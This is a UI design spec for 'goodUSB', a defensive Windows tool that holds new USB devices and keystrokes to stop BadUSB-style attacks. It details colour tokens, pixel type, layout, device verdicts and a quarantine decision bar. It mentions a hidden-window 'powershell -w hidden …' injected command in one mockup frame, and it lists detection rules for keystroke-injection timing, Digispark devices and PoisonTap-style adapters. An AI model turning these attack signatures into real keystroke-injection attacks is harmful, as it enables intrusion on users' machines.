# goodUSB · Design spec "THRESHOLD"

Status: v1 · 2026-12-15 · target: Rust, egui/eframe (glow), Windows 10/11 x64
Visual reference: `mockup.html` (open it locally; `?frame=A..E` shows one frame at 1280×800, `&motion=0` freezes it) and the five PNGs next to this file:

| Frame | File | Shows |
|---|---|---|
| A | `frame-a-armed.png` | ARMED, all four layers on, flash drive (VID_346D PID_5678) inspected, "Looks clean" toast |
| B | `frame-b-holding.png` | HOLDING, Keyboard Shield only (no admin service), 11 s left, verdict pending, keys decoded live |
| C | `frame-c-locked-takeover.png` | LOCKED takeover: new keyboard 16D0:0753 typing `powershell -w hidden …`, rule R1 fired, 6-digit unlock code half typed, countdown to Windows lock |
| D | `frame-d-held-quarantine.png` | HELD: storage+keyboard composite held with no drivers, descriptor dump, five decisions |
| E | `frame-e-sandbox-triage.png` | SANDBOX: drive read in an isolated VM, 14 files triaged by magic bytes and names |

All sizes are in DIP (egui "points"); 1 DIP = 1 physical px at 100 %. Colours are sRGB hex. Everything is square: corner radius is 0 everywhere.

---

## 1. Concept

**Threshold.** Ordered dithering decides each pixel by comparing a value against a threshold map. goodUSB decides each USB device by comparing what it claims to be against what it does. The interface is built from that one idea:

1. **Coverage is threat.** Every risk signal is drawn as dither *coverage*, the fraction of lit pixels in a Bayer pattern. Calm surfaces carry 1/16 grain. Clean is 4/16, caution or held is 8/16, danger is 14/16 to solid. You can read the threat level of a badge, a file or a layer from its texture alone, in greyscale, without colour.
2. **Luminance is urgency.** The app idles dark and sparse. As threat rises the screen literally gets brighter and denser, ending in the LOCKED takeover: a near-solid vermilion field over a 1-bit scrim of the desktop. The jump in luminance *is* the alarm.
3. **Time is dissolve.** Anything that counts down (the 15 s hold, the 3:00 countdown to the Windows lock, toast auto-dismiss, hold-to-confirm) is a Bayer dissolve. Pixels switch on or off in threshold order, so remaining time is remaining coverage.
4. **Layers are strata.** Protection is a stack of layers (Keyboard Shield, Quarantine Gate, Sandbox Reader, Storage Hardening). The rail shows the stack and which strata are active.
5. **1-bit honesty.** The visual voice is a 1-bit instrument: a custom 5×7 pixel face for state words and numbers, 12×12 pixel glyphs, hairline rules drawn as dotted B2 lines. Real data (descriptors, hex, hashes, keystrokes) is set in a plain monospace and never decorated.

What it is not: no gradients, no glass, no rounded cards, no glow, no emoji, no purple. Depth comes from dither (dithered drop shadows, dithered glyph shadows), never from blur.

Mode: this is an **Operate** surface. Layout, navigation and controls are standard desktop patterns (rail + list + inspector + activity dock, tabs, buttons, toggles, tables). The dither world contributes type, palette, density and one signature move: **coverage = threat**.

---

## 2. Product model the UI represents

### 2.1 Protection layers (the "modes"; they stack)

| Layer | What it does | Needs | Depends on |
|---|---|---|---|
| **Keyboard Shield** | Low-level keyboard hook. After any new USB interface arrives, all keystrokes are held for the settle window (15 s, configurable). If a *new keyboard* appears, keys stay held until it is unplugged or the user types the 6-digit unlock code **on that keyboard**; there is no mouse unlock and no auto-release while it is attached; at the cap (3:00 default) Windows locks. Typing rules R1–R3 also watch trusted keyboards. Held keys are logged and decoded. | nothing (per-user) | none |
| **Quarantine Gate** | Every new USB device is held with **no drivers loaded** (devnode disabled by the service). Descriptors are still read from the hub. The user decides what to allow. | privileged service (admin, once) | service |
| **Sandbox Reader** | A held mass-storage device's volume is read inside an isolated environment (WSL2 VM `goodusb-sbx`, or a built-in read-only FS parser), never mounted by Windows. Files are listed and triaged. Nothing is opened or executed. | privileged service | Quarantine Gate |
| **Storage Hardening** | Policy toggles: AutoRun/AutoPlay off · deny execute from removable · removable storage read-only. | privileged service | service |

Privileged service states: **running** (mint solid swatch), **stopped** (amber 8/16 swatch, "Start" action), **not installed** (hatch swatch, "Install…" action).

### 2.2 Global states (one word in the status block)

Precedence when several apply: **LOCKED > HOLDING > HELD > ARMED > OFF**.

| State | Meaning | Word | Ink |
|---|---|---|---|
| OFF | Master switch off. Devices are listed and logged, nothing is held or blocked. | `OFF` | ash |
| ARMED | Watching. Enabled layers active. | `ARMED` | mint |
| HELD | Quarantine Gate is holding ≥1 device awaiting a decision. Keyboard works (held devices have no drivers). | `HELD` | amber |
| HOLDING | Keyboard Shield settle window running: keystrokes held, countdown. Internal name: *settling*. | `HOLDING` | amber |
| LOCKED | A new keyboard interface appeared: keystrokes held until it is unplugged or its unlock code is typed on it. Never auto-releases while attached; at the cap (3:00) Windows locks (LockWorkStation). After sign-in, if it is still attached, the takeover returns with a new code. Takeover window shown. | `LOCKED` | vermilion |

Note on story: with Quarantine Gate on, a new keyboard is held driverless and can never type, so LOCKED only happens when the Gate is off or absent (frames B/C show the no-admin, Keyboard-Shield-only configuration).

### 2.3 Per-device gate state (shown in the device row and inspector)

`held m:ss` (amber) · `read-only` (t3) · `allowed once` (t3) · `trusted` (t3) · `sandbox` (t2) · `blocked` (verm) · `baseline` (time of arming, t3) · `removed hh:mm` (t-dis, row at 50 % for 60 s then moves to "Removed" group).

### 2.4 Verdict per device

`CLEAN` · `CAUTION` · `DANGER`, plus transient `SETTLING` (decision pending) and the neutral tag `BASELINE` (present when armed). Each verdict lists **reasons**, each with a severity: pass (check, mint), note (info, t2), warn (warn, amber), danger (cross, verm), pending (dither box, amber). Reasons always carry evidence in mono (e.g. `08/06/50`, `4 ms ±0.4`, `16D0:0753`).

Typing rules (engine-defined thresholds; the UI always shows the ID **and** the plain name):
- **R1 · faster than a human**: 5 inter-key gaps ≤ 20 ms.
- **R2 · machine-regular rhythm**: inter-key gaps too regular to be a person.
- **R3 · keys released faster than a finger**: key-down to key-up durations too short.
On a new keyboard any rule is a DANGER reason. On an already-trusted keyboard a rule firing locks Windows (setting "Lock Windows when a trusted keyboard trips a rule", on by default); the timeline records `Windows locked · rule R2` with the keyboard name.

Example reason catalogue (severity → reason):
- danger: Keyboard interface on a storage device · Keyboard interface on a brand-new device · VID:PID matches known attack platform (Digispark, …) · Faster than a human (R1) · Machine-regular rhythm (R2) · Keys released faster than a finger (R3) · Injected keystrokes (LLKHF_INJECTED) from a new device · USB network adapter appeared (PoisonTap-style) when not expected
- warn: Generic manufacturer string · No serial / synthetic serial · Virtual CD-ROM on a flash drive · Serial (COM) interface (microcontroller) · Descriptors changed since last trusted · Mouse interface on a non-mouse product
- note: Generic vendor and product strings on an otherwise plain drive · Vendor ID has no registered name
- pass: Exposes only a mass-storage interface · No keyboard, mouse, network, serial or CD-ROM · Keys during the hold were human-paced · Serial present and matches disk serial · Strings match the registered vendor

---

## 3. Colour

### 3.1 Neutrals ("carbon and bone")

| Token | Hex | Use |
|---|---|---|
| `ground` | `#0D0D0B` | window ground, inspector, title bar |
| `panel` | `#141412` | rail, dock, decide bar, toasts |
| `raised` | `#1C1B18` | hover rows, glyph plates, empty dissolve track, attention layer row |
| `selected` | `#262520` | selected list row / file row |
| `rule` | `#2F2E28` | hairlines, KV dotted separators |
| `rule-strong` | `#4A473E` | chip/tag borders, tree connectors, dotted leaders, scrollbar thumb |
| `control` | `#77725F` | borders of interactive controls (secondary button, toggle off, checkbox, key tokens), 3.2–4.1:1 on all surfaces |
| `t1` | `#ECE8DC` | primary text, values, primary button fill |
| `t1-hi` | `#FFFFFF` | primary button hover |
| `t1-lo` | `#D6D1C4` | primary button pressed |
| `t2` | `#B4AF9F` | secondary text, descriptions, evidence |
| `t3` | `#9A9483` | labels, timestamps, tertiary text (≥5.1:1 everywhere) |
| `t-dis` | `#5F5B50` | disabled text/glyphs only (exempt from contrast) |
| `on-ink` | `#0D0D0B` | text/glyphs on any solid state ink |
| `scrim` | `#050504` | takeover scrim pixels |
| `shadow` | `#000000` | dither shadows |

### 3.2 State inks (each state = ink, dim, field)

| State / risk | `ink` | `dim` (dither dots, glyph shadows) | `field` (status block, banner ground) | Text on solid ink |
|---|---|---|---|---|
| ARMED · CLEAN · "running" | **mint `#5FDCA4`** | `#2B6049` | `#0E1411` | `on-ink` (11.4:1) |
| HOLDING · HELD · CAUTION · SETTLING | **amber `#FFB224`** | `#71501A` | `#17120A` | `on-ink` (10.8:1) |
| LOCKED · DANGER | **vermilion `#FF5233`** | `#7C2C1D` | `#1A0D0A` | `on-ink` (6.0:1); never t1 on verm (2.6:1) |
| OFF · BASELINE · info | **ash `#9A9483`** | `#3C3A33` | `#121211` | `on-ink` |

Takeover-only surfaces: panel `#110A08`, inner rule `#3A1A13`, capture strip `#080504`, dissolve track `#2A1510`, hazard dark `#2A120C`, icon plate `#21110D`.

Rules
- State ink appears only where it carries meaning: the status block, title-bar state rule, layer swatches/toggles, badges, reasons, risky chips/tree nodes/hex bytes, file flags, countdown bars. Everything else is carbon/bone.
- Every coloured state is paired with a word and a coverage pattern (never colour alone).
- Text sits on solid colour only. Dither is never behind text, with one exception: ≤1/16 grain (D10) behind ≥35 DIP pixel display words.

### 3.3 Verified contrast (WCAG 2.x)

| fg \ bg | ground | panel | raised | selected | mint-field | amber-field | verm-field | takeover |
|---|---|---|---|---|---|---|---|---|
| t1 | 15.9 | 15.1 | 14.1 | 12.5 | 15.2 | 15.2 | 15.5 | 16.0 |
| t2 | 8.9 | 8.4 | 7.9 | 7.0 | 8.5 | 8.5 | 8.7 | 8.9 |
| t3 | 6.4 | 6.1 | 5.7 | 5.1 | 6.2 | 6.2 | 6.3 | 6.5 |
| mint | 11.4 | 10.8 | 10.1 | 9.0 | 10.9 | 10.9 | 11.1 | 11.4 |
| amber | 10.8 | 10.2 | 9.6 | 8.5 | 10.3 | 10.3 | 10.5 | 10.9 |
| verm | 6.0 | 5.7 | 5.3 | 4.8 | 5.8 | 5.8 | 5.9 | 6.1 |
| control (non-text) | 4.0 | 3.8 | 3.6 | 3.2 | 3.9 | 3.9 | 3.9 | 4.1 |

---

## 4. Typography

### 4.1 Faces (load from `C:\Windows\Fonts`, default instances only)

| egui family name | File(s) | Role |
|---|---|---|
| `ui` (= `FontFamily::Proportional`) | `segoeui.ttf` | UI text, prose |
| `ui-semibold` | `seguisb.ttf` | names, emphasis, toast titles |
| `label` | `bahnschrift.ttf` (default instance = Regular, wdth 100) | buttons, tabs, caps labels, badges, metrics |
| `mono` (= `FontFamily::Monospace`) | `CascadiaMono.ttf` (default = Regular 400); fallback `consola.ttf` | all data: IDs, hex, paths, hashes, timestamps, keystrokes |
| fallback for every family | `seguisym.ttf` if present | → · × − ✓ glyphs not in the primary face |
| **pixel** (custom, not a font file) | bitmaps in Appendix A | state words, countdowns, section titles, verdict labels, wordmark |

Never use: Bahnschrift weights/widths other than Regular, Cascadia/Consolas bold for UI, Segoe UI Variable, Segoe Light/Semilight below 20 DIP. Do not fake bold.

### 4.2 Scale

Vector text (size / line height in DIP; tracking via `TextFormat::extra_letter_spacing` in DIP):

| Role | Family | Size/LH | Tracking | Case | Colour | Used for |
|---|---|---|---|---|---|---|
| `ui.title` | ui-semibold | 22/28 | 0 | as data | t1 | inspector device name |
| `ui.lead` | ui | 15/22 | 0 | sentence | t1 | takeover explanation |
| `ui.toast` | ui-semibold | 14/20 | 0 | sentence | t1 | toast title, device name in takeover |
| `ui.body` | ui | 13/18 (prose 13/20) | 0 | sentence | t1/t2 | descriptions, reasons, status block text |
| `ui.strong` | ui-semibold | 13/18 | 0 | as data | t1 | device row name |
| `ui.small` | ui | 12/16 | 0 | sentence | t3/t2 | KV labels, annotations, banners, notes, timeline titles |
| `ui.micro` | ui | 11/16 | 0 | sentence | t2/t3 | file type column, hex notes |
| `lb.button` | label | 13/16 (sm: 12/16) | +0.26 (0.02 em) | sentence | per button | buttons, tabs |
| `lb.layer` | label | 12/16 | +0.72 (0.06 em) | UPPER | t1 | layer names |
| `lb.caps` | label | 11/14 (in 16 boxes) | +0.88 (0.08 em) | UPPER | ink/t1/t3 | badges, chips class, segmented filters, file flags (10/12) |
| `lb.micro` | label | 10/12 | +1.0 (0.10 em) | UPPER | t3 | metric labels, group labels, table headers, "ADMIN" tag (9/12) |
| `lb.metric` | label | 20/24 | 0 | numerals | t1 | KEYS HELD 3, KEYS BLOCKED 47 |
| `mono.value` | mono | 12/16 | 0 | as data | t1 | KV values, tree, hex bytes, instance paths (t3) |
| `mono.small` | mono | 11/16 (11/14 in layers) | 0 | as data | t2/t3 | sublines, timestamps, layer status, metas |
| `mono.tiny` | mono | 10/14 | 0 | as data | t3 | cadence axis labels |
| `mono.capture` | mono | 14/20 | 0 | as typed | t1 | dock keystroke strip |
| `mono.capture.xl` | mono | 20/28 | 0 | as typed | t1 | takeover keystroke strip |
| `mono.file` | mono | 12/16 (details 13/18) | 0 | as data | t1 | file names |

Pixel text (Section 5): sizes are integer multiples of the 5×7 cell ("×n" = n DIP per glyph pixel before device snapping).

| Role | Scale | Cap height | Use |
|---|---|---|---|
| `px.state` | ×5 | 35 | ARMED / HOLDING / HELD / LOCKED / OFF (status block), with D8 shadow |
| `px.count` | ×6 | 42 | status-block countdown (`11`, `4:52`), D8 shadow |
| `px.count.xl` | ×8 | 56 | takeover countdown |
| `px.alarm` | ×12 | 84 | takeover `UNPLUG` / `IT NOW` (two lines, 24 DIP gap), D8 shadow |
| `px.verdict` | ×3 | 21 | large verdict badge (CLEAN, CAUTION, DANGER, SETTLING) |
| `px.section` | ×2 | 14 | section titles (VERDICT, IDENTITY, CONFIGURATION, RAW DESCRIPTORS, STORAGE, INTERFACES, LAYERS, DEVICES, TIMELINE, LAST HOLD, THIS HOLD, DECIDE, FILE), banner titles, wordmark, takeover band title, `SEC` |
| `px.micro` | ×1 | 7 | `ON`/`OFF` inside the master switch only |

Numerals: Cascadia and Bahnschrift numerals are tabular by default; countdowns use pixel digits (monospaced by construction, 5 wide; `:` is 1 wide).

---

## 5. THRESHOLD 5×7 pixel face

- Cell: 5 wide × 7 tall. Narrow glyphs: `:` `.` `!` `·` `'` = 1 wide; `(` `)` and space = 3; `-` `<` `>` = 4. Bitmaps in **Appendix A.1** (A–Z, 0–9, `: - . / % + ! ? · ' ( ) < > = _ # ×`). The zero is slashed (`0` vs `O`).
- Advance: glyph width + 1 empty column. Line pitch 10 rows. Uppercase only; map lowercase input to uppercase.
- Rendering at scale ×n: physical px per glyph pixel `u = max(1, round(n × ppp))`. The laid-out width in DIP is `cols × u / ppp`, so at 125 % a ×5 word is drawn with 6 px cells (4.8 DIP) rather than blurred 6.25 px cells. Origin snapped to a physical pixel.
- Variants:
  - **Solid** (default).
  - **Dither-filled**: each lit glyph pixel is drawn through a mask texture (B2/B4 at level k, cell 1 physical px) anchored to the window origin. Used for the wordmark ("GOOD" B2 k2, "USB" solid) and optional textures.
  - **D8 shadow**: the same mask offset by (+1, +1) glyph pixels, drawn *first*, through B4 k8 in the state `dim` colour. Used on px.state, px.count and px.alarm.
- Implementation: merge horizontal runs of lit pixels per row into rects and emit one quad per run (a 6-glyph ×12 word is about 120 quads). Cache the mesh per (text, n, ppp, variant).

---

## 6. Spacing, grid, shape

- Base unit 4 DIP. Spacing scale: 2, 4, 6, 8, 10, 12, 16, 20, 24, 32, 40.
- Page gutters: 20 in the rail, 24 in the main area; column gap 24.
- Row heights: device row 56 · layer row 40 · group label 28 · KV row 24 · reason row 26 · tree row 22 · hex row 18 · timeline row 28 · file row 28 · table header 28 · tabs 40 · title bar 40.
- Control heights: button 32 (sm 28, big 40) · input 32 · toggle 18 (master 28) · segmented 22 · badge 18 (verdict 40) · chip 26 · key token 18 (takeover 22).
- Glyph plates: 32 (rows, glyph ×2), 44 (takeover, ×3), 56 (inspector, ×4).
- Strokes: 1 DIP hairlines, snapped to physical pixels (at 150 % a 1 DIP line is drawn 1 px or 2 px, never 1.5 px blurred). State rule 2 DIP. Focus ring 2 DIP with 2 DIP offset.
- Radius 0 everywhere. No drop shadows except D9 dither shadows on floating surfaces.

---

## 7. Layout

### 7.1 Main window 1280 × 800 (default), min 1024 × 680

```
x:0                    320                                                    1280
y:0   ┌─────────────────────────────────────────────────────────────────────────┐
      │ TITLE BAR 40 (wordmark · status sub-text · [log][settings] [–][□][×])   │
y:38  ├══════════════ state rule 2 DIP (D3) ═══════════════════════════════════─┤
y:40  │ RAIL 319 + 1 rule │ INSPECTOR 960 × 568 (dock expanded)                  │
      │ status 120|184    │   header 100 · [banner 56] · tabs 40 · content       │
      │ layers 197        │   [decide bar 104 when HELD]                         │
      │ devices hdr 40    │                                                      │
      │ device list fill  ├──────────────────────────────────────────────────────┤ y:608
      │                   │ DOCK 192: timeline 575 │ keystrokes 384              │
y:760 │ footer 40         │ (collapsed: 32 at y:768)                             │
y:800 └─────────────────────────────────────────────────────────────────────────┘
```

Exact rects at 1280×800 (x, y, w, h):

| Region | Rect | Notes |
|---|---|---|
| Title bar | 0, 0, 1280, 40 | drag region = everything except buttons; double-click toggles maximise |
| · app mark | 14, 14, 12, 12 | shield glyph ×1, fill level = state (OFF 0, ARMED 1, HOLD/HELD 2, LOCKED 4) |
| · wordmark | 36, 13 | pixel ×2 "GOODUSB", GOOD dither-filled B2 k2 |
| · sub-text | 142, 12 | ui.small t3, key fragment t2 (or state ink) |
| · log folder / settings | 1062 / 1102, 0, 40, 38 | icon buttons, 12×12 glyphs t2 |
| · min / max / close | 1142 / 1188 / 1234, 0, 46, 38 | hover raised; close hover verm with on-ink glyph |
| · state rule | 0, 38, 1280, 2 | D3 |
| Rail | 0, 40, 319, 760 | `panel`; 1 DIP `rule` at x 319. Vertical stack, heights below |
| · status block | 0, 40, 319, 120 (calm) / 184 (HOLDING, LOCKED) | |
| · layers | then 197 | 1 rule + 32 header + 4 × 40 + 4 |
| · devices header | then 40 | rules top and bottom |
| · device list | fill (scroll) | |
| · footer | 0, 760, 319, 40 | |
| Inspector | 320, 40, 960, 568 (dock expanded) / 960, 728 (dock collapsed) | `ground` |
| · header | 24, 20, 912, 64 (inspector-relative) | |
| · banner | 0, 100, 960, 56 | HELD, SANDBOX only; tabs then move to y 156 |
| · tabs | 0, 100 or 156, 960, 40 | |
| · content | below tabs + 1 → bottom | columns: left x 24 w 444, right x 492 w 444, top pad 20; scroll |
| · decide bar | 0, h−104, 960, 104 | HELD only |
| Dock expanded | 320, 608, 960, 192 | timeline 0..575, 1 rule, keystrokes 576..960 |
| Dock collapsed | 320, 768, 960, 32 | auto-collapses in HELD and SANDBOX views; user can toggle |
| Toast (in-app) | right 24, bottom 16 above dock; w 360 | e.g. 576, 404 at default |
| Takeover | full monitor scrim + panel 1040 × 672 centred | Section 8.21 |

### 7.2 Resizing

- Rail is fixed 320. Main area takes the rest.
- Inspector width < 900 (window < 1220): the two content columns stack (left above right, single column 100 %); the decide bar wraps into two rows (safe choices / hold choices, height 152); sandbox details pane becomes a right overlay drawer (288) opened by selecting a file.
- Window width < 1152: the dock's keystroke panel becomes a second tab inside the dock ("Timeline | Keystrokes").
- Window height < 720: the layers block collapses to a 40 DIP summary row ("LAYERS ▪▪▪▫ 3 of 4 · service running", click to expand as overlay) and the dock defaults to collapsed.
- Text never scales with window size; only DPI.

---

## 8. Components

States notation: rest / hover / pressed / focus / disabled / (special).

### 8.1 Title bar
Anatomy as 7.1. Hover on icon buttons: `raised` fill. Pressed: `selected`. Focus: ring inset 2. Close button: hover `verm` fill + `on-ink` glyph. Close = hide to tray (never quits); first time only, a toast: "goodUSB keeps protecting from the tray. Quit from the tray menu." LOCKED: title bar fill `verm-field`, rule solid verm. Sub-text examples: "Armed · 4 layers · service running · 442 baseline devices" · "Keyboard shield only · holding keyboard · new device settling" · "1 device held · waiting for your decision" · "Keyboard locked · new keyboard detected".

### 8.2 Status block (top of rail)
- Calm (ARMED, HELD, OFF), 120 tall: field = state `field`; D10 grain (B4 k1, cell 2, state dim) in the top 62 DIP only; px.state word at (20,20) with D8 shadow; master switch at (240,23); description at (20,68) w 280, ui.body 13/18 t2, max 2 lines.
  - ARMED copy: "Every new USB device waits, driverless, until you approve it. New input is held for 15 s." (without Quarantine: "Watching USB. Any new device holds the keyboard for 15 s before it can type.")
  - HELD: "1 device is waiting for you. It has no drivers, so it cannot type, mount or connect."
  - OFF: "Not protecting. USB devices are listed and logged; nothing is held." Grain replaced by D2 hatch (ash dim); word ash; switch off.
- Timed (HOLDING, LOCKED), 184 tall: word at (20,20); px.count ×6 at (20,72) (`11` + `SEC` ×2 baseline-aligned, 10 gap; LOCKED `2:52`, counting down **to the Windows lock**, not to a release); metric at (206,76) (`KEYS HELD` / `KEYS BLOCKED`, lb.micro + lb.metric); D4 dissolve bar at (20,132) 280×8; HOLDING actions at (20,148): [Release keyboard now] secondary sm (amber border, flex) + [Extend] ghost sm (+15 s). Release is disabled ("A new pointer appeared; wait for the timer") when a new mouse/pointer interface arrived during this hold. LOCKED line at (20,150): "Unplug it or type the code. Windows locks at 0:00." ui.small t2. LOCKED has **no** release button anywhere.
- Master switch 60×28: on = solid state ink, thumb 20×20 `on-ink` at (36,4), "ON" px ×1 `on-ink` at (10,10). Off = 1 DIP `control` border, thumb `control` at (4,4), "OFF" px ×1 t3 at (34,10). Accessible name "Protection on/off". Turning it off is immediate with an "Undo" toast, unless a device is HELD or the keyboard is held: then it is a hold-to-confirm (8.14).

### 8.3 Layers block (mode selector)
- Header 32: "LAYERS" px ×2 t2 at x 20; right-aligned service indicator: 8×8 swatch + "SERVICE" lb.micro t3 + state word lb.micro (running mint, stopped amber, not installed t2).
- Layer row 40: swatch 12×12 at (20,7) (on: B4 k8 in layer ink, mint by default, amber/verm when that layer is acting; off or unavailable: D2 hatch t3); name lb.layer at (42,4) + "ADMIN" tag (lb.micro 9/12, 1 DIP rule-strong box, h 14, pad 0 3) when the layer needs the service; status mono.small 11/14 t3 at (42,21) (ink-coloured when acting); toggle 36×18 at right 20, y 11.
- Row variants: on · off · **acting** (bg `raised`, swatch and toggle take the state ink, status e.g. "holding · 11 s left", "locked · new keyboard", "1 held · decide", "reading USB DISK · 14 files") · **unavailable** (name t3, hatch swatch, hatched disabled toggle, status explains: "needs admin service · Install…", "needs Quarantine gate"). "Install…" is an underlined t1 link that opens the service setup sheet (8.25).
- Statuses (examples): Keyboard shield "15 s hold after new input" · Quarantine gate "new devices wait, no drivers" · Sandbox reader "WSL2 VM ready · network off" (or "built-in parser · WSL2 not found") · Storage hardening "no AutoRun · no exec · read-only" (lists the sub-toggles that are on; "2 of 3" when partial).
- Clicking a row (not the toggle) opens that layer's settings section. Toggling a layer off while it is acting (device held / keyboard held) requires hold-to-confirm.

### 8.4 Devices header and list
- Header 40: "DEVICES" px ×2 t2 at (20,12) + count mono.small t3; segmented filter [USB | ALL] at right 16, top 8, h 22.
- Groups (28): "NEW SINCE ARMED n", "BASELINE n", "REMOVED n" (collapsed by default). lb.micro t3, count t2.
- Row 56: plate 32×32 at (16,12), `raised` (selected: `t1` plate with `ground` glyph, an inverted 1-bit selection); glyph ×2 by device class (usb, keyboard, mouse, network, serial, disk, cdrom, camera, hub, chip); name ui.strong t1 at (60,9) w ≤150 ellipsis; sub mono.small t2 at (60,29) w ≤166 ("346D:5678 · storage · E:"); badge top-right (right 16, y 9); gate state or time bottom-right (right 16, y 31) mono.small.
- States: rest · hover `raised` · selected `selected` · focus ring inset · settling (2 DIP D4 amber progress line along the row bottom) · removed (all text t-dis, glyph t-dis, gate text "removed 13:20").
- Keyboard: ↑/↓, Home/End, PgUp/PgDn; Enter moves focus into the inspector. A new device arrival inserts at the top of "NEW SINCE ARMED" with the reveal transition (M2) and becomes selected if nothing else is selected or the arrival is HELD/LOCKED.

### 8.5 Risk badges
- Small (lists, takeover): height 18, 1 DIP border in ink, padding 0 6 0 3, gap 5: swatch 10×10 + label lb.caps 11 (UPPER, +0.08 em).
  - CLEAN: mint text and border, swatch B4 k4 mint.
  - CAUTION / HELD: amber, swatch B4 k8 amber.
  - SETTLING: amber, swatch breathes B4 k2↔k14 (8 fps, only while visible).
  - DANGER: solid verm fill, `on-ink` label, swatch B4 k6 `on-ink` (dark holes in the plate).
  - BASELINE: t3 label, `rule-strong` border, swatch D2 hatch t3.
- Verdict (inspector header): height 40, padding 0 12 0 7, gap 9: swatch 24×24 + label px ×3. DANGER is the solid-plate version. Under it: ui.small t2 summary ("5 checks passed · 1 note", "Verdict in 11 s", "2 findings · 2 notes").

### 8.6 Inspector header (100)
Plate 56×56 `raised` with class glyph ×4 (t1; verm when DANGER) at (0,0); name ui.title at (72,−2); line ui.body t2 at (72,28) ("USB mass storage · Port 3 on Hub 1 · E: read-only · allowed by you 13:11:29"); instance path mono.value t3 at (72,48) with copy glyph button; verdict block right-aligned.

### 8.7 Banner (HELD / SANDBOX), 56 tall, full inspector width
2 DIP D3 rule at top in the state ink (SANDBOX: t2); field fill (HELD amber-field, SANDBOX panel); content at x 24: glyph ×2 (lock amber / chip t1) + title px ×2 ("HELD · NO DRIVERS LOADED" amber, "SANDBOX · NEVER MOUNTED" t1) + paragraph ui.small t2 with a t1 semibold lead sentence + right meta mono.small t2 ("held 0:41 / since 13:52:10", "image 14.9 GiB / indexed in 1.8 s").

### 8.8 Tabs
Height 40, padding 0 14, lb.button 13 t2; counts mono.small t3 after the label ("Interfaces 5", "Raw 75 B", "Files 14", "Storage pending"). Selected: t1 + 2 DIP t1 underline (inset 14 both sides). Hover: 2 DIP **dotted** underline (D3, t2), so tentative is half coverage and committed is full. Focus: ring inset 2. Right side: ghost sm actions [Copy report] [Export JSON]. Tabs are data-driven: Overview · Descriptors · Interfaces · Driver stack · Storage (if storage) · HID (if HID) · Network (if NIC) · Serial (if COM) · Files (if sandboxed) · Properties.

Tab contents:
- **Overview**: Verdict reasons, Identity (KV), Interfaces (chips), Configuration (tree), plus one class summary (Storage / HID / Network / Serial KV).
- **Descriptors**: full tree incl. IADs, HID descriptors, string descriptors (index, langid, value), BOS/SS companion if present, then the raw hex dump.
- **Interfaces**: one block per Windows interface: class word, interface GUID, symbolic link, friendly name, plus class data (COM port name, MAC address, drive letter, volume GUID).
- **Driver stack**: per devnode: service, driver file + version, INF + section, provider, date, upper/lower filters, problem code.
- **Storage**: SCSI vendor/product/rev/serial, capacity (human + exact bytes), partition style + partitions, volume label / FS / serial / letter, read-only state, "metadata only, files never opened" note with lock glyph.
- **HID**: per collection usage page/usage, input/output/feature report lengths, button caps / value caps counts, report descriptor hex.
- **Properties**: every PnP property as a searchable, sortable KV table (key name in mono t3, value in mono t1), e.g. install date, first install, last arrival, container ID, location paths, parent, children, problem code.

### 8.9 Section title
px ×2 t2 + 10 gap + dotted leader (1 DIP D3 line in rule-strong, flex) + optional note ui.small t3 (may include a 12 glyph, e.g. lock + "metadata only, files never opened"; or a link "how this is decided" which opens a popover listing the rules). Height 16, margin-bottom 8, section gap 20 (12 in tight columns).

### 8.10 Verdict reason row (26)
Glyph 12 (pass check mint · note info t2 · warn amber · danger cross verm · pending D15 amber) + 10 gap + text ui.body t1 (ellipsis; full text in tooltip) + evidence mono.value t2 right-aligned.

### 8.11 Key/value table
Row 24: label 132 wide ui.small t3 · value mono.value t1 (ellipsis, middle-ellipsis for paths) · annotation ui.small t2 (10 left margin). Separator: 1 DIP D3 dotted line in `rule` along the bottom (none on the last row). Hover: `raised` background bleeding 8 DIP left/right + copy glyph button (12 glyph, 24×24 hit) at right 4. Click on copy or Ctrl+C on the focused row copies the value; Ctrl+Shift+C copies "Label: value". Feedback: the copy glyph swaps to a mint check for 1.2 s. Values are selectable text.
Skeleton value (pending): D5 bar, height 8, width varies (96–180).

### 8.12 Interface chips
Height 26, 1 DIP rule-strong border, padding 0 9 0 7, gap 7: glyph 12 t2 + class lb.caps t1 ("USB DEVICE", "DISK", "VOLUME", "WPD", "KEYBOARD", "MOUSE", "HID", "NETWORK", "SERIAL", "CD-ROM") + detail mono.small t3 ("a5dcbf10", "E: RO", "COM7", "×3"). Wrap with 6 gaps. Risky classes (KEYBOARD, MOUSE, NETWORK, SERIAL, CD-ROM on new devices) use verm border, verm class text and verm glyph. Pending chip: `rule` border containing a D5 skeleton 96×8. Click opens the Interfaces tab at that interface.

### 8.13 Descriptor tree and raw dump
- Tree rows 22; indent 20 per level; connectors 1 DIP rule-strong (elbow at x = (level−1)×20+6, 11 DIP down then 9 right; continuing verticals for non-last siblings). Node tag: lb.caps 10/14 t2 in a 1 DIP rule-strong box h16 padding 0 4 ("DEVICE", "CONFIG 1", "IAD", "IF 0", "HID", "EP 0x81"); detail mono.value t1 with secondary parts t3. Risky node (e.g. a HID boot keyboard on a storage device): tag border and text verm, detail verm. Nodes collapse/expand with chevr/chevd glyphs (keyboard ←/→).
- Raw dump rows 18: label 30 wide lb.micro t3 ("DEV", "CFG", "IF0", "EP", "HID", "STR"), bytes mono.value t2 with meaningful fields t1 (VID/PID, wTotalLength, class triplets, report length) and risky bytes on a verm plate with `on-ink` text, note ui.micro t3 right-aligned ("VID 090C · PID 1000", "boot keyboard"). Wrap a descriptor onto a second unlabeled row after 10–12 bytes. Copy-as-hex on the section note.

### 8.14 Decide bar (Quarantine approval, HELD)
Height 104, `panel`, 1 DIP top rule.
- Row 1 (y 16, h 20): "DECIDE" px ×2 t1 · recommendation ui.body t2 with the action in t1 semibold ("Recommended: **read-only storage**; the keyboard interface stays disabled.") · right, only when a keyboard or pointer interface is present: keyboard glyph + "Exposes a keyboard: full access needs a 3 s hold" ui.small verm.
- Row 2 (y 48): big buttons (h 40), left to right: **recommended** action as primary (default focus) · the other safe actions as secondary · spacer · the full-access actions as hold buttons.
- Actions and semantics:
  | Action | Effect | Shown when |
  |---|---|---|
  | Allow as read-only storage | Enable only the mass-storage interface(s); volume mounted read-only + no-exec; every other interface stays disabled | device has mass storage |
  | Send to sandbox | Device stays driverless; raw blocks go to the Sandbox Reader; the volume is never mounted by Windows; opens the Files tab | mass storage + Sandbox Reader available |
  | Keep blocked | Stays held, no drivers, until unplugged. Secondary checkbox in a popover: "Always block this device" | always |
  | Allow once | All interfaces enabled until unplug; Keyboard Shield still holds the keyboard for the settle window after drivers load | always |
